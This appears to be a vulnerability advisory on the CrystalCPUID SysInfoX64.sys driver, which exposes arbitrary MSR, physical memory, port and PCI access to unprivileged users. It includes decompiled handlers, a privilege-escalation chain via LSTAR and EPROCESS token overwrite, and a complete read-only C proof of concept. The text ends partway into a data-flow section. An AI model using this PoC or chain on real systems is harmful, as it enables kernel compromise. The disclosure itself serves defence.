# Crystal Dew World SysInfoX64.sys — Arbitrary Physical Memory and MSR Access via \\.\CrystalSysInfo (Local Privilege Escalation)

Vulnerability type: Local privilege escalation (insufficient access control in a kernel driver that exposes dangerous kernel primitives; CWE-782 Exposed IOCTL with Insufficient Access Control / CWE-749 Exposed Dangerous Method)

Product: Crystal Dew World (hiyohiyo) CrystalCPUID (bundles the user-mode library `SysInfoX64.dll` and the kernel driver `SysInfoX64.sys`)

Affected version: CrystalCPUID 4.15.5.0 (last release, 2009-05-09; still available from the vendor's official archive). `SysInfoX64.sys` has not been rebuilt since 2005 and is shipped unchanged in this package.

(Driver: `SysInfoX64.sys`, x64, 18,128 bytes, SHA-256 `7049f3c939efe76a5556c2a2c04386db51daf61d56b679f4868bb0983c996ebb`, PE timestamp 2005-09-18 21:24:12 UTC, device `\Device\CrystalSysInfo` plus symbolic link `\DosDevices\CrystalSysInfo`. The user-mode component `SysInfoX64.dll` contains the strings `CreateServiceA` / `StartServiceA` / `OpenServiceA` / `ControlService` / `DeleteService`, `SysInfoX64.sys` and `\\.\CrystalSysInfo`, showing that the product registers the driver as a kernel service and loads it at runtime.)

Preconditions: `SysInfoX64.sys` is already loaded on the target (running `CrystalCPUIDx64.exe` makes `SysInfoX64.dll` register and start the kernel service automatically; an administrator can also load the same-hash file manually with `sc create` / `sc start`). The attacker is any local standard user; no administrator rights and no user interaction are required.

Suggested severity: CVSS v3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` (7.8). Tentative: it assumes that the default DACL of `\Device\CrystalSysInfo` allows a standard user to open the device; the restricted-token check is part of the reproduction procedure below.

Contact: 13314692694

Proof-of-concept video: [SysInfoX64.mp4](./SysInfoX64.mp4)

Download link: https://crystalmark.info/download/archive/CrystalCPUID/CrystalCPUID415x64.zip

Vendor proof:

Crystal Dew World (hiyohiyo)

![image-20261220140044734](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220140044734.png)

![image-20261220140147706](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220140147706.png)

## 1. Vulnerability Description

CrystalCPUID is a CPU / chipset / hardware information utility published by Crystal Dew World (author hiyohiyo, also the author of CrystalDiskInfo and CrystalDiskMark). The package ships a user-mode library `SysInfoX64.dll` and a kernel driver `SysInfoX64.sys`: the DLL registers the driver as a service, starts it and opens the device `\\.\CrystalSysInfo`, and the driver's `IRP_MJ_DEVICE_CONTROL` dispatch routine wraps MSR, I/O port, physical memory and PCI configuration space access into more than a dozen IOCTLs for user mode.

**How the driver is loaded**: CrystalCPUID is a portable package (the ZIP contains only the exe / dll / sys / data files; there is no installer). `CrystalCPUIDx64.exe` is a 64-bit MFC application (built 2009-05-09) whose PE manifest declares `requestedExecutionLevel level="requireAdministrator"`, so launching it triggers a UAC elevation prompt. It calls `LoadLibraryA("SysInfoX64.dll")` + `GetProcAddress` to reach the DLL's exports `CreateSysInfo` / `DestroySysInfo`; `SysInfoX64.dll` imports `OpenSCManagerA` / `CreateServiceA` / `StartServiceA` / `OpenServiceA` / `ControlService` / `DeleteService` and uses the `SysInfoX64.sys` file name and the `CrystalSysInfo` service name from its own strings to register and start the bundled driver, then opens the device with `CreateFileA("\\\\.\\CrystalSysInfo")`. The DLL exports `CreateSysInfo`, `DestroySysInfo`, `ReadMSR`, `WriteMSR` and `_MemReadBlock`, which are wrappers around the IOCTLs in the table below — in other words, the product by design exposes "arbitrary MSR / physical memory access" as a public API to user mode.

The driver entry point `DriverEntry` (`0x16010`) only performs stack-cookie initialization and then enters `sub_12240`, which registers the dispatch table and creates the device:

```c
DriverObject->MajorFunction[0]  = (PDRIVER_DISPATCH)sub_11F50;   // IRP_MJ_CREATE
DriverObject->MajorFunction[2]  = (PDRIVER_DISPATCH)sub_11F50;   // IRP_MJ_CLOSE
DriverObject->MajorFunction[14] = (PDRIVER_DISPATCH)sub_11F50;   // IRP_MJ_DEVICE_CONTROL
DriverObject->DriverUnload      = (PDRIVER_UNLOAD)sub_11EA0;

RtlInitUnicodeString(&DeviceName, L"\\Device\\CrystalSysInfo");
v2 = IoCreateDevice(DriverObject, 0x390u, &DeviceName, 0x9C40u, 0, 0, &DeviceObject);
if ( v2 >= 0 )
{
    memset(DeviceObject->DeviceExtension, 0, 0x390u);
    RtlInitUnicodeString(&DestinationString, L"\\DosDevices\\CrystalSysInfo");
    v2 = IoCreateSymbolicLink(&DestinationString, &DeviceName);
    if ( v2 < 0 )
        IoDeleteDevice(DeviceObject);
}
```

> [Figure 1: IDA decompilation of sub_12240 (0x12240) — MajorFunction table registration, IoCreateDevice creating \Device\CrystalSysInfo, and the \DosDevices\CrystalSysInfo symbolic link.]
>
> ![image-20261220140243773](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220140243773.png)

> [Figure 2: IDA decompilation of DriverEntry (0x16010) — stack-cookie initialization followed by a tail jump to sub_12240.]
>
> ![image-20261220140554811](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220140554811.png)

The device is created with a bare `IoCreateDevice` (the API takes no security descriptor, and the driver does not switch to `IoCreateDeviceSecure` with an SDDL, so the device uses the default DACL). Device type is `0x9C40` and `Characteristics = 0` (no `DO_BUFFERED_IO` / `DO_DIRECT_IO` / `DO_EXCLUSIVE`). Because every IOCTL's method bits are 0 (`METHOD_BUFFERED`), the I/O manager still allocates a `SystemBuffer` according to the IOCTL's own method bits, and the driver reads and writes user data through `AssociatedIrp.SystemBuffer` throughout.

The entry point of `IRP_MJ_DEVICE_CONTROL` is `sub_11F50`. For `IRP_MJ_CREATE` / `IRP_MJ_CLOSE` it only maintains an open count (`dword_14190` incremented/decremented); for IOCTLs it dispatches directly on `IoControlCode` (`Parameters.Read.ByteOffset.LowPart`, which shares stack offset +0x18 with `Parameters.DeviceIoControl.IoControlCode`) to the individual handler. **The caller's identity is never checked in this function**:

```c
CurrentStackLocation = a2->Tail.Overlay.CurrentStackLocation;
a2->IoStatus.Information = 0;
MajorFunction = CurrentStackLocation->MajorFunction;
v4 = *(_QWORD *)(a1 + 64);                       // DeviceObject->DeviceExtension
v7 = 0xC0000002;                                 // STATUS_NOT_IMPLEMENTED
if ( !MajorFunction )              { ++dword_14190; goto complete; }   // IRP_MJ_CREATE: open count only
if ( MajorFunction == 2 )          { --dword_14190; goto complete; }   // IRP_MJ_CLOSE: open count only
if ( MajorFunction != 14 )         goto complete;                      // all other IRPs: not implemented

LowPart = CurrentStackLocation->Parameters.Read.ByteOffset.LowPart;    // = IoControlCode
switch ( LowPart )
{
  case 0x9C402604:   // RDMSR
      v7 = sub_11010(ioctl, SystemBuffer, InputBufferLength,
                     SystemBuffer, OutputBufferLength, &IoStatus.Information);
      break;
  case 0x9C402608:   // WRMSR
      v7 = sub_11050(ioctl, SystemBuffer, InputBufferLength,
                     SystemBuffer, OutputBufferLength, &IoStatus.Information);
      break;
  case 0x9C406480:   // physical memory read
      v7 = sub_111B0(SystemBuffer, InputBufferLength, SystemBuffer,
                     OutputBufferLength, &IoStatus.Information);
      break;
  case 0x9C40A4C0:   // physical memory write
      v7 = sub_112B0(SystemBuffer, InputBufferLength, SystemBuffer,
                     OutputBufferLength, &IoStatus.Information);
      break;
  /* ... remaining branches are listed in the table below ... */
}
a2->IoStatus.Status = v7;
IofCompleteRequest(a2, 0);
```

> [Figure 3: IDA decompilation of sub_11F50 (0x11F50) — IRP_MJ_DEVICE_CONTROL dispatch on IoControlCode.]
>
> ![image-20261220140747676](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220140747676.png)

All IOCTLs and their capabilities (addresses are IDA function addresses; ImageBase 0x10000):

| IOCTL | Handler | Behavior |
|-------|---------|----------|
| `0x9C402604` | `sub_11010` | **Arbitrary MSR read**: the MSR index is the first dword of user input, and the `__readmsr` result is written back as 8 bytes; no index allowlist and **no input/output buffer length check** |
| `0x9C402608` | `sub_11050` | **Arbitrary MSR write**: `__writemsr(in[0], in[1] + (in[2] << 32))`; no allowlist, no length check |
| `0x9C402664` | inline | Writes the open count `dword_14190` to `SystemBuffer` and sets `Information = 4`; **no buffer length check, no NULL check** |
| `0x9C406400` / `0x9C406404` / `0x9C406408` | `sub_110A0` | **Arbitrary I/O port read**: `in al / in ax / in eax` selected by the code, port from `in[0]`; requires `InputBufferLength == 4` and output length >= width; no port allowlist |
| `0x9C406480` | `sub_111B0` | **Arbitrary physical memory read**: 12-byte input `{phys_addr_low32, width(1/2/4), count}`; `MmMapIoSpace`, then copy `width*count` bytes to the output buffer |
| `0x9C406500` | `sub_11D40` | **Arbitrary PCI configuration read**: 8-byte input `{bus/devfn, offset}`; `HalGetBusDataByOffset(PCIConfiguration, ...)`; bus, device and offset are all user-controlled |
| `0x9C40A440` / `0x9C40A444` / `0x9C40A448` | `sub_11130` | **Arbitrary I/O port write**: `out al / out ax / out eax`; port `in[0]`, value `in[1]`; no allowlist |
| `0x9C40A4C0` | `sub_112B0` | **Arbitrary physical memory write**: input >= 12 bytes `{phys_addr_low32, width, count}`, data from +12; `MmMapIoSpace`, then write |
| `0x9C40A540` | `sub_11E10` | **Arbitrary PCI configuration write**: input >= 8 bytes, data from +8; `HalSetBusDataByOffset(PCIConfiguration, ...)` |
| `0x9C40A580` | `sub_11650` | `IoConnectInterrupt`: interrupt slot index from user input, **no bounds check** |
| `0x9C40A5C0` | `sub_113C0` | **Physical-to-physical memory copy**: 16-byte input `{src_phys, dst_phys, width, count}`; two `MmMapIoSpace` calls, then element-wise copy |
| `0x9C40A600` | `sub_11540` | **Physical memory fill**: 16-byte input `{phys_addr, value, width, count}`; `MmMapIoSpace`, then element-wise write of the same value |

### 1. Arbitrary MSR read/write

`0x9C402604` enters `sub_11010`. The whole function is three lines: it takes the first dword of the user buffer as the MSR index, executes `rdmsr`, writes the 64-bit result back into the same `SystemBuffer`, and returns success:

```c
__int64 __fastcall sub_11010(__int64 a1, unsigned int *in, __int64 inlen,
                             _QWORD *out, int outlen, _DWORD *info)
{
  *out = __readmsr(*in);   /* MSR index = user's in[0]; no allowlist */
  *info = 8;               /* claims 8 bytes written regardless of OutputBufferLength */
  return 0;
}
```

> [Figure 4: IDA decompilation of sub_11010 (0x11010) — __readmsr with a user-supplied MSR index.]
>
> ![image-20261220140900221](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220140900221.png)

`0x9C402608` enters `sub_11050`; the index, the low 32 bits and the high 32 bits all come from the user buffer:

```c
__writemsr(*in, in[1] + ((unsigned __int64)in[2] << 32));
```

> [Figure 5: IDA decompilation of sub_11050 (0x11050) — __writemsr with user-controlled index and 64-bit value.]
>
> ![image-20261220140921417](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220140921417.png)

Reading `IA32_LSTAR (0xC0000082)` directly yields the kernel virtual address of `KiSystemCall64`, defeating KASLR; writing `IA32_LSTAR` is the classic route to ring-0 code execution (systems with HVCI/VBS intercept that WRMSR, but the physical memory write path is not affected). Reading `IA32_TIME_STAMP_COUNTER (0x10)` is a harmless read-only check.

### 2. Arbitrary physical memory read/write

Physical memory read, `sub_111B0`:

```c
if ( inlen != 12 ) return STATUS_INVALID_PARAMETER;
unsigned n = in[1] * in[2];                       /* width * count, 32-bit multiplication */
if ( outlen < n ) return STATUS_INVALID_PARAMETER;
void *p = MmMapIoSpace((PHYSICAL_ADDRESS)in[0], n, MmNonCached);
switch ( in[1] )
{
  case 1: qmemcpy(out, p, in[2]); break;
  case 2: for ( i = 0; i < in[2]; i++ ) ((WORD *)out)[i]  = ((WORD *)p)[i];  break;
  case 4: for ( i = 0; i < in[2]; i++ ) ((DWORD *)out)[i] = ((DWORD *)p)[i]; break;
  default: ...;
}
MmUnmapIoSpace(p, n);
*info = outlen;                                   /* set to the output buffer length, not the copied length */
```

> [Figure 6: IDA decompilation of sub_111B0 (0x111B0) — MmMapIoSpace over a user-specified physical address, then copy.]
>
> ![image-20261220140948577](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220140948577.png)

Physical memory write, `sub_112B0`, has the same structure: `InputBufferLength >= 12 + width * count`, with the data to write starting at input offset +12:

```c
if ( inlen < 0xC ) return STATUS_INVALID_PARAMETER;
v7 = in[1] * in[2];
if ( inlen < v7 + 12 ) return STATUS_INVALID_PARAMETER;
PhysicalAddress.QuadPart = in[0];                 /* 32-bit address, zero-extended to 64 bits */
v9 = MmMapIoSpace(PhysicalAddress, v7, MmNonCached);
/* write the data at in + 12 element by element according to the width */
```

> [Figure 7: IDA decompilation of sub_112B0 (0x112B0) — physical memory write.]
>
> ![image-20261220141014052](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220141014052.png)

Two more direct physical memory primitives:

- `0x9C40A5C0` / `sub_113C0`: copies the contents of a source physical address to a destination physical address (physical-to-physical), 16-byte input `{src, dst, width, count}`;
- `0x9C40A600` / `sub_11540`: fills a physical address with a user-supplied value (physical memory memset), 16-byte input `{pa, value, width, count}`.

> [Figure 8: IDA decompilation of sub_113C0 (0x113C0) and sub_11540 (0x11540) — physical memory copy / physical memory fill.]
>
> ![image-20261220141043765](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220141043765.png)
>
> ![image-20261220141058117](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220141058117.png)
>
> 

Physical memory write is the most direct path to local privilege escalation: locating and overwriting the `Token` pointer of the current process's `EPROCESS`, or overwriting kernel page tables, can elevate a normal process to SYSTEM. Combined with the KASLR information obtained by reading `LSTAR` through `0x9C402604`, the entire chain requires no administrator rights.

### 3. Arbitrary I/O port and PCI configuration access

Port read `sub_110A0` (`0x9C406400/404/408`) requires `InputBufferLength == 4` and output length >= width; the port number comes from user input and is passed directly to `__inbyte / __inword / __indword`. Port write `sub_11130` (`0x9C40A440/444/448`) requires `InputBufferLength >= width + 4` and executes `__outbyte / __outword / __outdword` with a user-supplied port and value. Neither has a port allowlist.

> [Figure 9: IDA decompilation of sub_110A0 (0x110A0) / sub_11130 (0x11130) — __inbyte/__inword/__indword and __outbyte/__outword/__outdword.]
>
> ![image-20261220141151747](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220141151747.png)
>
> ![image-20261220141203205](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220141203205.png)

PCI configuration read `sub_11D40` (`0x9C406500`) requires an 8-byte input; the low byte of `*a1` encodes `device/function`, the next byte is the bus number, and `a1[1]` is the configuration space offset:

```c
if ( inlen != 8 ) return STATUS_INVALID_PARAMETER;
BusDataByOffset = HalGetBusDataByOffset(
                    PCIConfiguration,
                    (unsigned __int8)BYTE1(*a1),                       /* bus */
                    (32 * (*a1 & 7)) | ((unsigned __int8)*a1 >> 3),    /* slot */
                    out, a1[1], Length);                              /* offset; length = output buffer length */
```

PCI configuration write `sub_11E10` (`0x9C40A540`) requires an input of at least 8 bytes; the data starts at +8 and its length is `InputBufferLength - 8`, written through `HalSetBusDataByOffset(PCIConfiguration, ...)`:

```c
if ( inlen < 8 ) return STATUS_INVALID_PARAMETER;
if ( HalSetBusDataByOffset(PCIConfiguration,
                           (unsigned __int8)BYTE1(*a1),
                           (32 * (*a1 & 7)) | ((unsigned __int8)*a1 >> 3),
                           in + 2, a1[1], inlen - 8) != inlen - 8 )
    return STATUS_UNSUCCESSFUL;
```

> [Figure 10: IDA decompilation of sub_11D40 (0x11D40) / sub_11E10 (0x11E10) — HalGetBusDataByOffset / HalSetBusDataByOffset.]
>
> ![image-20261220141236301](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220141236301.png)
>
> ![image-20261220141247180](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220141247180.png)

A PCI configuration write can remap a device BAR: once a BAR points at an arbitrary physical address, ordinary MMIO accesses become arbitrary physical memory accesses. It can also rewrite chipset / PCIe root complex configuration directly, making it a high-severity primitive on par with the physical memory write.

### 4. No caller validation anywhere in the chain

A review of the `SysInfoX64.sys` import table shows that not a single security-related API is imported: there is no `SeAccessCheck`, `SeTokenIsAdmin`, `SeCaptureSubjectContext`, `SeReleaseSubjectContext`, `PsReferencePrimaryToken`, `ZwQueryInformationToken`, `ExGetPreviousMode`, `RtlEqualSid` or `IoValidateDeviceIoControlAccess`, and the device is not created with `IoCreateDeviceSecure`. The driver has only 17 imports:

```
RtlInitUnicodeString, __C_specific_handler, MmUnmapIoSpace, MmMapIoSpace,
IoDisconnectInterrupt, IoConnectInterrupt, IoCreateDevice, KeInsertQueueDpc,
ZwClose, IoDeleteSymbolicLink, IofCompleteRequest, KeInitializeDpc,
IoCreateSymbolicLink, KeClearEvent, IoDeleteDevice,
HalGetBusDataByOffset, HalSetBusDataByOffset
```

> [Figure 11: IDA Imports window — 17 imports, none of SeAccessCheck / SeTokenIsAdmin / IoValidateDeviceIoControlAccess or similar caller-validation APIs.]
>
> ![image-20261220141258742](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220141258742.png)

`sub_11F50` only compares `IoControlCode`; it never inspects the calling process, its token, or the previous processor mode. `sub_11010` / `sub_111B0` / `sub_112B0` and the other handlers contain no origin checks either. Whether a normal user can open the device object ultimately depends on the default DACL inherited when `IoCreateDevice` is called without a security descriptor (derived from the creating SYSTEM token's DefaultDacl). This must be confirmed in an isolated VM with WinObj / accesschk; at the code level there is no second line of defense.

### 5. Additional defects in the same driver

- **The MSR interface performs no buffer length validation at all**: `sub_11010` writes the 8-byte MSR result to `SystemBuffer` regardless of `OutputBufferLength`. With `InputBufferLength = 4` and `OutputBufferLength = 1`, the I/O manager allocates only 4 bytes while the driver writes 8, producing a kernel pool out-of-bounds write (CWE-787). Conversely, `sub_11050` reads 12 bytes without validating `InputBufferLength`, allowing a pool out-of-bounds read.
- **NULL pointer write in `0x9C402664`**: this branch writes `dword_14190` to `SystemBuffer` without a NULL check. When both `InputBufferLength` and `OutputBufferLength` are 0, the I/O manager allocates no buffer, and the driver dereferences NULL — any normal user can trigger a bugcheck (local denial of service).
- **32-bit multiplication overflow in `width * count`**: `sub_111B0` / `sub_112B0` / `sub_113C0` / `sub_11540` all compute the mapping length with `in[1] * in[2]` and compare it against the limit. With `width = 4, count = 0x40000001` the product wraps to 4, bypassing the length check while the element-wise loop still transfers the original count, causing a large out-of-bounds read/write.
- **`MmMapIoSpace` return value not checked**: when the mapping fails and returns NULL, the driver continues with `qmemcpy` / element-wise accesses and passes NULL to `MmUnmapIoSpace`, resulting in an immediate bugcheck.
- **No bounds check in `0x9C40A580`**: `sub_11650` addresses the device extension with `56 * index` (the extension is only `0x390` bytes) and reads `off_14100[index]` as the interrupt service routine. `index` comes entirely from user input and is not checked against `< 16`, allowing an out-of-bounds read of kernel memory and an `IoConnectInterrupt` call with an arbitrary function pointer.

## Exploit PoC

```c
/*
 * sysinfo_poc.c
 *
 * Crystal Dew World SysInfoX64.sys (driver bundled with CrystalCPUID 4.15.5.0).
 * The IOCTLs of the \\.\CrystalSysInfo device perform no caller validation;
 * an unprivileged user can use the driver to read arbitrary MSRs, arbitrary
 * physical memory, arbitrary I/O ports and arbitrary PCI configuration space.
 *
 * This PoC performs read-only verification only. It does not contain any write
 * primitive (WRMSR / physical memory write / physical memory copy or fill /
 * port write / PCI configuration write). Write primitives should only be
 * tested separately in an isolated VM; one wrong value can bugcheck at once.
 *
 * Build (x64):
 *   x86_64-w64-mingw32-gcc -O2 -municode -o sysinfo_poc.exe sysinfo_poc.c
 *
 * Usage (run as a standard user, or via runas /trustlevel:0x20000):
 *   sysinfo_poc.exe /probe                     open the device and read the version/open count
 *   sysinfo_poc.exe /msr 0x10                  read an arbitrary MSR (example: TSC)
 *   sysinfo_poc.exe /lstar                     read IA32_LSTAR (0xC0000082)
 *   sysinfo_poc.exe /phys 0xF0000 32           read 32 bytes at a physical address
 *   sysinfo_poc.exe /smbios                    scan 0xF0000-0xFFFFF for SMBIOS/RSDP
 *   sysinfo_poc.exe /port 0x80                 read one byte from an I/O port
 *   sysinfo_poc.exe /port 0xCF8 4              read four bytes from an I/O port
 *   sysinfo_poc.exe /pci 0 0 0 0x00 4          PCI config read: bus dev fn offset len
 *
 * Prerequisite: the driver must be loaded (run CrystalCPUID, or as administrator:
 *   sc create SysInfoX64 type= kernel start= demand binPath= C:\test\SysInfoX64.sys
 *   sc start SysInfoX64); otherwise CreateFile returns error 2.
 */

#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <stdio.h>
#include <stdarg.h>
#include <wchar.h>
#include <stdint.h>
#include <stdlib.h>

#define IOCTL_RDMSR       0x9C402604
#define IOCTL_WRMSR       0x9C402608   /* not used by this PoC */
#define IOCTL_VERSION     0x9C402664
#define IOCTL_IN8         0x9C406400
#define IOCTL_IN16        0x9C406404
#define IOCTL_IN32        0x9C406408
#define IOCTL_PHYS_READ   0x9C406480
#define IOCTL_PCI_READ    0x9C406500
#define IOCTL_OUT8        0x9C40A440   /* not used by this PoC */
#define IOCTL_PHYS_WRITE  0x9C40A4C0   /* not used by this PoC */
#define IOCTL_PCI_WRITE   0x9C40A540   /* not used by this PoC */

static HANDLE g_dev = INVALID_HANDLE_VALUE;
static FILE  *g_log;

static void logw(const wchar_t *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vfwprintf(stdout, fmt, ap);
    va_end(ap);
    fflush(stdout);
    if (g_log) {
        va_start(ap, fmt);
        vfwprintf(g_log, fmt, ap);
        va_end(ap);
        fflush(g_log);
    }
}

static BOOL ioctl_buf(DWORD code, const void *in, DWORD inlen,
                      void *out, DWORD outlen, DWORD *ret)
{
    DWORD br = 0;
    BOOL ok = DeviceIoControl(g_dev, code, (LPVOID)in, inlen,
                              out, outlen, &br, NULL);
    if (ret) *ret = br;
    return ok;
}

static int cmd_probe(void)
{
    DWORD ver = 0xFFFFFFFF, ret = 0;
    if (!ioctl_buf(IOCTL_VERSION, &ver, 0, &ver, sizeof(ver), &ret)) {
        logw(L"[!] IOCTL 0x9C402664 失败 err=%lu\n", GetLastError());
        return 1;
    }
    logw(L"[+] 设备打开成功，版本/打开计数 = %lu（返回 %lu 字节）\n", ver, ret);
    return 0;
}

static int cmd_msr(DWORD index)
{
    DWORD in = index, ret = 0;
    uint64_t val = 0;
    if (!ioctl_buf(IOCTL_RDMSR, &in, sizeof(in), &val, sizeof(val), &ret)) {
        logw(L"[!] RDMSR(0x%08lX) 失败 err=%lu\n", index, GetLastError());
        return 1;
    }
    logw(L"[+] RDMSR(0x%08lX) = 0x%016llX（%lu 字节）\n",
         index, (unsigned long long)val, ret);
    return 0;
}

/* physical memory read: {phys_addr_low32, width, count}; output length >= width*count */
static BOOL read_phys(DWORD pa, DWORD width, DWORD count, void *out, DWORD outlen)
{
    DWORD req[3];
    req[0] = pa; req[1] = width; req[2] = count;
    return ioctl_buf(IOCTL_PHYS_READ, req, sizeof(req), out, outlen, NULL);
}

static int cmd_phys(DWORD pa, DWORD len)
{
    BYTE buf[256];
    if (len > sizeof(buf)) len = sizeof(buf);
    if (!read_phys(pa, 1, len, buf, len)) {
        logw(L"[!] 物理读 0x%08lX 失败 err=%lu\n", pa, GetLastError());
        return 1;
    }
    logw(L"[+] PHYS[0x%08lX..0x%08lX] =\n    ", pa, pa + len);
    for (DWORD i = 0; i < len; i++) logw(L"%02X ", buf[i]);
    logw(L"\n    ascii: ");
    for (DWORD i = 0; i < len; i++)
        logw(L"%lc", (buf[i] >= 32 && buf[i] < 127) ? buf[i] : L'.');
    logw(L"\n");
    return 0;
}

static int cmd_smbios(void)
{
    BYTE buf[16];
    for (DWORD pa = 0xF0000; pa < 0x100000; pa += 16) {
        if (!read_phys(pa, 1, 16, buf, 16)) continue;
        if (!memcmp(buf, "_SM_", 4) || !memcmp(buf, "_SM3", 4) ||
            !memcmp(buf, "_RSD", 4)) {
            logw(L"[+] %hs 签名 @ 物理 0x%08lX: %02X %02X %02X %02X %02X %02X %02X %02X\n",
                 !memcmp(buf, "_SM_", 4) ? "_SM_" :
                 !memcmp(buf, "_SM3", 4) ? "_SM3" : "_RSD",
                 pa, buf[0], buf[1], buf[2], buf[3],
                 buf[4], buf[5], buf[6], buf[7]);
            return 0;
        }
    }
    logw(L"[-] 0xF0000-0xFFFFF 未找到 SMBIOS/RSDP 签名（固件可能不同）\n");
    return 1;
}

static int cmd_port(DWORD port, DWORD width)
{
    DWORD in = port, ret = 0;
    BYTE out[8] = {0};
    DWORD code = (width == 1) ? IOCTL_IN8 : (width == 2) ? IOCTL_IN16 : IOCTL_IN32;
    if (width != 1 && width != 2 && width != 4) {
        logw(L"[!] 宽度只能是 1/2/4\n");
        return 2;
    }
    if (!ioctl_buf(code, &in, sizeof(in), out, width, &ret)) {
        logw(L"[!] IN 端口 0x%lX 失败 err=%lu\n", port, GetLastError());
        return 1;
    }
    if (width == 1)      logw(L"[+] in al,  0x%04lX = 0x%02X\n",  port & 0xFFFF, out[0]);
    else if (width == 2) logw(L"[+] in ax,  0x%04lX = 0x%04X\n",  port & 0xFFFF, *(WORD *)out);
    else                 logw(L"[+] in eax, 0x%04lX = 0x%08lX\n", port & 0xFFFF, *(DWORD *)out);
    return 0;
}

/* PCI config read: in = {bus<<8 | dev<<3 | fn, offset}; length = output length */
static int cmd_pci(DWORD bus, DWORD dev, DWORD fn, DWORD off, DWORD len)
{
    DWORD req[2];
    BYTE out[32];
    DWORD ret = 0;
    if (len > sizeof(out)) len = sizeof(out);
    req[0] = ((bus & 0xFF) << 8) | ((dev & 7) << 3) | (fn & 7);
    req[1] = off;
    if (!ioctl_buf(IOCTL_PCI_READ, req, sizeof(req), out, len, &ret)) {
        logw(L"[!] PCI 读失败 err=%lu\n", GetLastError());
        return 1;
    }
    logw(L"[+] PCI[b=%lu d=%lu f=%lu off=0x%02lX] = ", bus, dev, fn, off);
    for (DWORD i = 0; i < len; i++) logw(L"%02X ", out[i]);
    logw(L"\n");
    return 0;
}

int wmain(int argc, wchar_t **argv)
{
    WCHAR logpath[MAX_PATH];
    GetModuleFileNameW(NULL, logpath, MAX_PATH);
    WCHAR *slash = wcsrchr(logpath, L'\\');
    if (slash) wcscpy(slash + 1, L"sysinfo_poc.log");
    else wcscpy(logpath, L"sysinfo_poc.log");
    g_log = _wfopen(logpath, L"a, ccs=UTF-8");

    logw(L"\n=== Crystal SysInfoX64.sys \\\\.\\CrystalSysInfo PoC（只读） ===\n");

    g_dev = CreateFileW(L"\\\\.\\CrystalSysInfo",
                        GENERIC_READ | GENERIC_WRITE,
                        FILE_SHARE_READ | FILE_SHARE_WRITE,
                        NULL, OPEN_EXISTING, 0, NULL);
    if (g_dev == INVALID_HANDLE_VALUE) {
        logw(L"[!] 打开 \\\\.\\CrystalSysInfo 失败 err=%lu（驱动未加载？）\n", GetLastError());
        return 1;
    }
    logw(L"[+] CreateFileW(\\\\.\\CrystalSysInfo) ok\n");

    if (argc < 2) {
        logw(L"用法:\n");
        logw(L"  %ls /probe\n", argv[0]);
        logw(L"  %ls /msr <hex-index>\n", argv[0]);
        logw(L"  %ls /lstar\n", argv[0]);
        logw(L"  %ls /phys <hex-addr> <len>\n", argv[0]);
        logw(L"  %ls /smbios\n", argv[0]);
        logw(L"  %ls /port <hex-port> [1|2|4]\n", argv[0]);
        logw(L"  %ls /pci <bus> <dev> <fn> <hex-offset> <len>\n", argv[0]);
        CloseHandle(g_dev);
        return 2;
    }

    int rc = 2;
    if (!wcscmp(argv[1], L"/probe")) {
        rc = cmd_probe();
    } else if (!wcscmp(argv[1], L"/msr") && argc > 2) {
        rc = cmd_msr(wcstoul(argv[2], NULL, 0));
    } else if (!wcscmp(argv[1], L"/lstar")) {
        rc = cmd_msr(0xC0000082);
    } else if (!wcscmp(argv[1], L"/phys") && argc > 3) {
        rc = cmd_phys(wcstoul(argv[2], NULL, 0), wcstoul(argv[3], NULL, 0));
    } else if (!wcscmp(argv[1], L"/smbios")) {
        rc = cmd_smbios();
    } else if (!wcscmp(argv[1], L"/port") && argc > 2) {
        DWORD w = (argc > 3) ? wcstoul(argv[3], NULL, 0) : 1;
        rc = cmd_port(wcstoul(argv[2], NULL, 0), w);
    } else if (!wcscmp(argv[1], L"/pci") && argc > 6) {
        rc = cmd_pci(wcstoul(argv[2], NULL, 0), wcstoul(argv[3], NULL, 0),
                     wcstoul(argv[4], NULL, 0), wcstoul(argv[5], NULL, 0),
                     wcstoul(argv[6], NULL, 0));
    } else {
        logw(L"[!] 参数错误，直接运行查看用法\n");
    }

    CloseHandle(g_dev);
    logw(L"done - read only, nothing was written\n");
    return rc;
}
```

> Note: the PoC source is reproduced from the tested build. Its comments are translated for readability, but the console/log strings remain Chinese exactly as in the tested binary. Only the ASCII output fields (`RDMSR(...)`, `PHYS[...]`, `PCI[...]`, `CreateFileW(...) ok`) are needed for interpretation.

> The PoC performs read-only verification only. Physical memory write (`0x9C40A4C0` / `0x9C40A5C0` / `0x9C40A600`), `WRMSR` (`0x9C402608`), port write (`0x9C40A440/444/448`) and PCI configuration write (`0x9C40A540`) are deliberately excluded; on a real machine a single write primitive can bugcheck immediately.

# Code Analysis

## 1. Data flow

```
Unprivileged user process (standard user, or a restricted token from runas /trustlevel:0x20000)
